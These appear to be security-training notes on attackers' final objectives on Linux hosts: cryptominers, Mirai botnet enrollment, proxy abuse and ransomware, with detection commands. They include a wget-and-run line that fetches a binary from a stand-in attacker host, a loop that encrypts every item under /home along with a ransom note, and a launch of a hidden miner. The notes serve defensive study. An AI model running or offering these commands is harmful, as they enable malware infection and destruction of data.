# Impact - Final Objectives

## Cryptominer Installation

### Dota3 Example
```bash
nohup /tmp/.X26-unix/.rsync/initall 2>&1&
```

**Indicators**:
- XMRig process running
- High CPU usage
- Network connections to mining pools
- Monero wallet addresses in config

### Detection
```bash
ausearch -i -x xmrig
ps aux | grep xmrig
netstat -tnlp | grep mining-pool
```

## Botnet Enrollment

### Mirai Example
```bash
wget http://attacker.thm/mirai.bin
chmod +x mirai.bin
./mirai.bin
```

**Behavior**:
- DDoS attacks
- Scanning for new victims
- Command from C2 server

## Use as Proxy

**Goals**:
- Send phishing emails (reputation)
- Host malware
- Route attacker traffic

## Ransomware

### Targeting Linux
- ESXi hypervisors
- Docker containers
- Physical servers

### Encryption
```bash
# Encrypt all files
for file in /home/*; do openssl enc -aes-256 -in $file -out $file.enc; done

# Ransom note
cat > /home/RANSOM.txt << 'NOTE'
Your files have been encrypted...
NOTE
```

## Detection

✅ High CPU usage (cryptominer)  
✅ Network scanning (botnet)  
✅ File encryption (ransomware)  
✅ New processes (malware)  
✅ Unusual network connections  

